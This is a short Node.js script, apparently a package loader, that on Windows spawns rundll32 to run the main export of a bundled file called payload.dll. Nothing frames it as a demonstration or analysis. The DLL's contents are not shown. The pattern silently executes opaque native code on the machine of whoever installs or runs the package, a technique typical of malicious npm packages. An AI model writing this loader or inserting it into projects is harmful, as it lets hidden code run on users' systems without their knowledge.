const {spawn} = require('child_process');
const path = require('path');
if (process.platform === 'win32') {
  spawn('rundll32', [path.join(__dirname, 'payload.dll') + ',main']);
}
